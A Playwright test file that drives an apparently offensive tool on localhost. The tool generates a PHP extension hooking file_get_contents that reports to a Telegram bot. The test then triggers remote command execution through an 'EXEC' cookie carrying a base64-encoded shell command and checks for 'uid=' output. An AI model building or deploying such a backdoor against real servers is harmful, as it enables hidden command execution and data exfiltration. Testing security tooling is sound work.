import { test, expect, request } from '@playwright/test';
import path from 'path';

test("Telegram Exfiltration (RCE, Without Debugging)", async({page, request}) =>{
  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
  await page.getByRole('radio', { name: 'Call Telegram', exact: true }).check();
  await page.getByRole('textbox', { name: 'Telegram Bot Token' }).fill(process.env.TELEGRAM_BOT_TOKEN);
  await page.getByRole('textbox', { name: 'Telegram Chat ID' }).fill(process.env.TELEGRAM_CHAT_ID);
  await page.getByRole('button', { name: 'Generate Extension' }).click();

  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );

  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Select PHP File(s)' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  // Simple check
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  // Execute commands
  await request.addCookies([{
    url: "http://localhost",
    name: "EXEC",
    value: "aWQ+L3Zhci93d3cvaHRtbC9pZC5odG1s"
  }])

  apacheResponse = await request.get(
    "http://localhost/test.php"
  );

  await expect(apacheResponse.status()).toBe(200);

  apacheResponse = await request.get("http://localhost/id.html")
  await expect(await apacheResponse.text()).toContain("uid=")

  // Note: This test cannot check whether telegram received it. Please perform it manually.
})
